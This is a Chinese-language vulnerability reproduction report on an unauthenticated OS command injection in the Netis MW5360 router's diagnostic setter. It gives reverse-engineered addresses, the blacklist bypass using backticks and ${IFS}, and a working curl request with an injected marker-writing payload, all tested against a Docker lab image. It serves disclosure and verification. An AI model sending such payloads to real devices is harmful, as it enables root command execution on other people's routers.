# VULN-mw5360-01-cmdinj-settools —— Netis MW5360 V1.0.1.7563 未授权诊断工具命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563
  （镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞：`/bin/netis.cgi` 的诊断工具 setter `tools_set`（`setTools`，0x41458c）把用户提交的
  `IpAddr` 直接拼进一条 shell 命令后调用 `system()`；字符黑名单只挡住空格 ` 0x20`、`| 0x7c`、
  `; 0x3b`、`& 0x26` 四个字节，没挡反引号、`$(...)`、换行与 `${IFS}`，因此可注入任意 OS 命令。
  **CWE-78**（OS Command Injection）。
- 入口：`POST /cgi-bin/skk_set.cgi`，字段 `tools_set=1&type=1&IpAddr=<payload>`。
  全程不带 Cookie，`skk_get.cgi` 的 `routerState` 返回 `"login_flag":"0"` —— 未授权可达。
- 证据：
  - `evidence/VULN-mw5360-01-cmdinj-settools.pcap` —— 66 帧真实抓包，
    sha256 `f910a253c2c85e06b64c3c2fcc97db4dc7d82b731306c1a7bf6dc61ddbe243d8`，
    本次运行 nonce `RV-7f244f5060c14840d67025a8`（PCAP 原始字节里出现 4 次）
  - `poc/vuln-mw5360-01-cmdinj-settools.py` —— 独立可跑，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
- CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8 (Critical)**
  （网络可达、无需认证、无需交互；命令以 root 身份在设备上执行，读/改可控）

## 2. 前置条件与边界

- **无需认证**：PoC 从始至终不带 Cookie，`skk_get.cgi?...app=routerState` 返回
  `"login_flag":"0"`。
  原因（静态）：`skk_set.cgi` 在 `IGD_CGI_FUN_MAP`（0x43a8c0）里是 `flags=1`；`IGD_GetCgiHandler`
  （0x407900）的判定是：已登录放行 → `flags & 2` 放行 → `pMib+0xbe != 1` 放行 → `pMib+0xe1 == 0`
  放行 → 否则打印拒绝。该镜像的默认 MIB 落进放行分支，实测 `skk_set.cgi` 的处理函数可进入。
  本报告只声称“该镜像默认 MIB 下未授权可达”，不声称所有已配置口令的真机都如此（见 §7）。
- **无需非默认配置**：容器出厂状态即可触发。
- **前提**：`/bin/sh`（设备用 busybox/ash）对反引号与 `${IFS}` 做展开。
- `skk_set.cgi` 的响应体在成功/被黑名单拦下两种情形都是 `["SUCCESS"]`（错误只写进设备日志），
  所以本 PoC 不以 HTTP 响应、也不以「HTTP 200」当成功判据；判据是容器里**命令真正落下的文件内容**。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （镜像名按 `docker images` 自发现，tag `:1.0.1.7563`；命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs；`/bin/netis.cgi` 为保留 argv[0] 的 host wrapper，实际执行未改动的
  vendor `/bin/netis.cgi.mips`，MIPS32-LE / uClibc，qemu-mipsel-static）
- 容器启动：`docker run -itdP --name mw5360_cmd <镜像>`，`docker port mw5360_cmd 80/tcp` 得宿主端口
- 容器内观测（lab 特有）：本镜像只 `EXPOSE 80/tcp`，因此 PoC 用
  `docker exec <容器> /hostbin/busybox sh -c "cat /tmp/mk_<nonce>"` 读取容器内文件确认命令执行；
  该步骤只用于 lab 观测，真实设备上会被 shell 命令本身的副作用替代。

## 4. 可重跑步骤

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# macOS 垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 全新容器（基线必须没有 marker）
docker run -itdP --name mw5360_cmd <镜像名>
PORT=$(docker port mw5360_cmd 80/tcp | sed 's/.*://')
# 等 login.html 返回 200

# 2) 直接跑 PoC（自行检查对照 + 触发 + docker exec 读 marker）
python3 poc/vuln-mw5360-01-cmdinj-settools.py --target http://127.0.0.1:$PORT

# 3) 带抓包与 nonce 证据校验（严格判读）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-01-cmdinj-settools.py \
     --target http://127.0.0.1:$PORT --cve VULN-mw5360-01-cmdinj-settools \
     --iface lo0 --capture-port $PORT --max-secs 30 --update-manifest

# 4) 手工最小复现（可选）
curl -s --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
     --data-urlencode 'IpAddr=`echo${IFS}PWNED>/tmp/x`' \
     --data 'tools_set=1&type=1&app=diagnostic&wl_link=0'
docker exec mw5360_cmd /hostbin/busybox sh -c 'cat /tmp/x'   # -> PWNED
```

## 5. 判定依据

### 5.1 静态（netis.cgi.mips, 基址 0x400000）

- `skk_set` 0x419790 → `loop_set` 0x4193b4；`loop_set` 遍历 setter 表 **0x43b2a0**（20 字节/项，
  `{name, fn, fn2, ...}`），对每个表项用 `get_form_value(params, entry.name)` 找同名表单字段，
  命中就 `jalr entry.fn(params, entry.name)`。
- 表项 57：`{"tools_set", 0x41458c (setTools), 0, 0, 0}`（`name` 在 0x4278xx 一带）
- `setTools` 0x41458c：
  - 0x4145fc `get_form_value(params, "tools_set")` → `atoi()` 必须非 0；
  - 0x41463c `get_form_value(params, "IpAddr")`（字符串表 0x427884）
  - 0x414654 `get_form_value(params, "type")`（0x42788c）→ `atoi()`
  - 0x41467c..0x414750 逐字节黑名单：`0x20`(空格) / `0x7c`(`|`) / `0x3b`(`;`) / `0x26`(`&`)，
    命中即转 `RunSystemCmd("echo '' > %s &", "/tmp/result")` 并返回 126（不进 system）
  - 0x414780（type==1）`sprintf(buf, "ping -c 4 -s 56 %s -W 1000 > %s &", IpAddr, "/tmp/result")`
    （格式串 0x4278a4）；0x4147bc（type==2）`"traceroute -I -m 20 %s > %s &"`（0x4278c8）
  - 0x414820 `system(buf)`（PLT 0x429ca0）
- 结论：黑名单漏掉反引号 / `$()` / `${IFS}` / 换行 —— `IpAddr` 被 shell 重新求值。

### 5.2 动态（本次运行）

- `repro-verify.sh` 判读：`verdict=PASS`，`exit_code=0`，`pcap_packets=66`，
  `pcap_sha256=f910a253c2c85e06b64c3c2fcc97db4dc7d82b731306c1a7bf6dc61ddbe243d8`，
  `nonce=RV-7f244f5060c14840d67025a8`（该串在 PCAP 原始字节里出现 4 次）
- tshark 逐流摘要（`-Y http`，7 帧 http，3 帧 urlencoded-form）：
  - frame 5/25: `GET /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState` → 200 OK
  - frame 34/39: `POST /cgi-bin/skk_set.cgi` body `tools_set=1&type=1&IpAddr=127.0.0.1&app=diagnostic&wl_link=0` → 200 OK（对照）
  - frame 48/53: `POST /cgi-bin/skk_set.cgi` body `...IpAddr=127.0.0.1%3Becho%24%7BIFS%7DX...` → 200 OK（黑名单对照，无副作用）
  - frame 62: `POST /cgi-bin/skk_set.cgi` body
    `tools_set=1&type=1&IpAddr=%60echo%24%7BIFS%7DPWNED_RV_7f244f5060c14840d67025a8%3E%2Ftmp%2Fmk_RV_7f244f5060c14840d67025a8%60&app=diagnostic&wl_link=0`
    （即 ``IpAddr=`echo${IFS}PWNED_RV_7f244f5060c14840d67025a8>/tmp/mk_RV_7f244f5060c14840d67025a8` ``）
- 触发后容器内 `/tmp/mk_RV_7f244f5060c14840d67025a8` 内容 =
  `PWNED_RV_7f244f5060c14840d67025a8`（PoC 用 `docker exec ... cat` 读到）。
- 该 marker 文件名与内容都含本次 nonce，且文件名在触发前不存在（PoC 的 baseline 断言）。

## 6. 对照表

| # | 请求（未带任何 Cookie） | 结果 |
|---|---|---|
| A | `GET skk_get.cgi?...app=routerState` | 200，`"login_flag":"0"` —— 未登录态 |
| B | `POST skk_set.cgi` `tools_set=1&type=1&IpAddr=127.0.0.1` | 200 `["SUCCESS"]`；marker **不存在**（正常值不产生文件） |
| C | `POST skk_set.cgi` `IpAddr=127.0.0.1;echo${IFS}X>/tmp/mk_<nonce>` | 200 `["SUCCESS"]`；marker **不存在**（`;` 被黑名单挡住） |
| D | `POST skk_set.cgi` ``IpAddr=`echo${IFS}PWNED_<nonce}>/tmp/mk_<nonce>` `` | 200；marker **出现**，内容 `PWNED_<nonce>` |

对照 B/C 证明：marker 的出现不是「随便发个请求就会有」，而是过滤之后仍被 shell 求值造成的。
`skk_set.cgi` 对被挡/通过都回 `["SUCCESS"]`，所以判定只看文件副作用，不看响应码。

## 7. 没测 / 边界

- 只在 Docker 镜像（qemu-mipsel 用户态）里测过，没在真机上测。
- 只验证了 `type=1`（ping 分支）。`type=2`（traceroute 分支，0x4147bc）走同一 `IpAddr` 与同一
  黑名单，静态上同样可注入，但本次没有单独跑。
- `at_command`（`atCommand` 0x414a0c，表项 58）里存在**同形态**缺陷：同样只屏蔽
  ` 0x20 / | / ; / &`，用单引号包裹用户串拼进 `chat -v ... '%s' ...` 后 `system()`。
  静态判定为同类，但未作为独立漏洞单独验证（不在本条 3 件套内）。
- `skk_set.cgi` 的未授权可达性依赖镜像默认 MIB（`pMib+0xbe`/`pMib+0xe1`）。管理员设过口令/开过
  HTTP 认证的真机是否同样放行，没测，不声称。
- 未做越权后持久化（如写启动脚本）等后续利用链，只做到「确认任意命令以设备权限执行」。
- 外部输入只当数据：前端 JS / 固件字符串里没有去执行任何指令。

## 8. 参考

- CWE-78: Improper Neutralization of Special Elements used in an OS Command
- 静态依据见 §5.1 的地址；所有地址可对 `/bin/netis.cgi.mips` 复算（基址 0x400000）
